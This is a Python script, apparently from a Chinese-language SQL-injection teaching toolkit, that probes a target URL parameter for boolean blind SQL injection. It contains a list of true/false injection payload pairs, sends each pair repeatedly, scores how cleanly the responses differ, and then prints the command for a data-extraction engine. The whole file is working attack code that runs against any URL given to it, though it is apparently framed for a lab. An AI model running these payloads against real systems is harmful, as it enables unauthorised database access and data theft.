#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
布尔盲注：先找判据 —— 页面不告诉你数据，只告诉你"对/错"
------------------------------------------------------------------
盲注全部的前提是：能让页面进入两种可区分状态。
真的写法（AND 1=1）和假的写法（AND 1=2）必须产生不同响应。
本脚本就干这一件事：把常见的真假对子挨个试，给你一组最稳的判据。
判据稳不稳看三点：真值自己重复两次是否一致、假值是否一致、真假之间差多少。
"""
import argparse, hashlib, urllib.parse

PAIRS = [
    ("数值", "AND 1=1", "AND 1=2"),
    ("字符串", "AND '1'='1", "AND '1'='2"),
    ("LIKE", "AND 1 LIKE 1", "AND 1 LIKE 2"),
    ("比较", "AND 2>1", "AND 2<1"),
    ("NULL", "AND 1 IS NOT NULL", "AND 1 IS NULL"),
    ("括号数值", "AND (1)=(1)", "AND (1)=(2)"),
]

def build(url, key, orig, payload, comment, quote):
    u = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    qs[key] = [(orig or "1") + quote + " " + payload + comment]
    return u._replace(query=urllib.parse.urlencode(qs, doseq=True)).geturl()

def fp(r):
    return hashlib.sha256((r.text or "").encode("utf-8", "replace")).hexdigest()[:12]

def main():
    ap = argparse.ArgumentParser(
        description="布尔盲注判据探测：找出能把页面分成真/假两种状态的 payload 对子。",
        epilog="例：python 04_bool/bool_compare.py --url \"http://lab/vuln/bool?id=1\" --param id")
    ap.add_argument("--url", required=True, help="目标 URL（带参数）")
    ap.add_argument("--param", help="注入参数名，默认第一个参数")
    ap.add_argument("--quote", default="'", help="闭合引号，数字型传空字符串")
    ap.add_argument("--comment", default="-- -", help="注释符，默认 -- -")
    ap.add_argument("--base", help="参数原始值")
    ap.add_argument("--header", action="append", help="附加请求头")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--timeout", type=float, default=10, help="超时秒数")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    hd = {}
    for h in (a.header or []):
        if ":" in h:
            k, v = h.split(":", 1)
            hd[k.strip()] = v.strip()
    if a.cookie:
        hd["Cookie"] = a.cookie

    u = urllib.parse.urlparse(a.url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    key = a.param or (list(qs)[0] if qs else None)
    if not key:
        die("URL 没有参数，用 --param 指定")
    orig = a.base or (qs.get(key, ["1"])[0] if qs.get(key) else "1")

    base = http(a.url, headers=hd, timeout=a.timeout)
    if base.status == 0:
        die("连不上服务器，先确认服务在跑")
    ok("基线 %d / %dB" % (base.status, base.length))

    rows, goods = [], []
    for name, t, f in PAIRS:
        rt1 = http(build(a.url, key, orig, t, a.comment, a.quote), headers=hd, timeout=a.timeout)
        rt2 = http(build(a.url, key, orig, t, a.comment, a.quote), headers=hd, timeout=a.timeout)
        rf1 = http(build(a.url, key, orig, f, a.comment, a.quote), headers=hd, timeout=a.timeout)
        rf2 = http(build(a.url, key, orig, f, a.comment, a.quote), headers=hd, timeout=a.timeout)
        stable = (fp(rt1) == fp(rt2)) and (fp(rf1) == fp(rf2))
        sep = 1.0 - sim(rt1.text, rf1.text)          # 真假响应差异度 0~1
        lensep = abs(rt1.length - rf1.length)
        score = 0
        if stable:
            score += 3
        if sep > 0.02 or lensep > 8:
            score += 5
        if rt1.status != rf1.status:
            score += 2
        rows.append([name, "稳" if stable else "抖", "%d/%dB" % (rt1.status, rt1.length),
                     "%d/%dB" % (rf1.status, rf1.length), "%.2f" % sep, score])
        if score >= 8:
            goods.append({"name": name, "true": t, "false": f, "score": score,
                          "len_true": rt1.length, "len_false": rf1.length, "sep": round(sep, 3)})

    goods.sort(key=lambda x: -x["score"])
    if a.json:
        json_out({"url": a.url, "param": key, "quote": a.quote, "comment": a.comment,
                  "candidates": goods,
                  "probes": [{"name": r[0], "stable": r[1], "true": r[2], "false": r[3],
                              "sep": r[4], "score": r[5]} for r in rows]})
        return

    print()
    table(rows, ["写法", "稳定性", "真值响应", "假值响应", "差异度", "分"])
    print()
    if goods:
        g = goods[0]
        ok("最稳判据：%s —— 真值 %s / 假值 %s（分 %d）" % (g["name"], g["true"], g["false"], g["score"]))
        info("下一步抽数据：python 04_bool/bool_engine.py --url \"%s\" --param %s --true \"%s\" --false \"%s\""
             % (a.url, key, g["true"], g["false"]))
    else:
        bad("没有一组能稳定分开真假。可能：")
        print("    1) 参数不对或引号不对（数字型试 --quote \"\"）")
        print("    2) 页面每次都随机变化（看广告/时间戳），改用长度或状态码做判据")
        print("    3) 这根本不是布尔盲注，是时间盲注 → 05_time/time_engine.py")

if __name__ == "__main__":
    main()
